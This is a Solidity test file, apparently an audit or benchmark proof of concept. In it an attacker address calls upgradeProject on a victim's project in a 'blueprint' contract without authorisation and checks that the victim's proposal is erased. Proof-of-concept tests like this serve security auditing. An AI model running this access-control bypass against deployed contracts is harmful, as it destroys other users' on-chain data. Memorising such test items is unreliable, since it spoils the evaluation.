// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_234_L08_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xB0B);
    address internal constant ATTACKER = address(0xA11CE);

    function _setupVictimProject() internal returns (bytes32 pid) {
        pid = bytes32(uint256(0x1234));
        vm.prank(VICTIM);
        blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam", "serverURL");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        bytes32 pid = _setupVictimProject();

        (, bytes32 proposalBefore, ) = blueprint.getProjectInfo(pid);
        assertTrue(proposalBefore != bytes32(0), "victim proposal not set");

        vm.prank(ATTACKER);
        bool ok = _bypass(
            "anyoneUpgradesProject",
            address(blueprint),
            abi.encodeWithSignature("upgradeProject(bytes32)", pid)
        );
        assertTrue(ok, "bypass failed");

        (, bytes32 proposalAfter, ) = blueprint.getProjectInfo(pid);
        assertEq(proposalAfter, bytes32(0), "proposal not erased");
    }
}
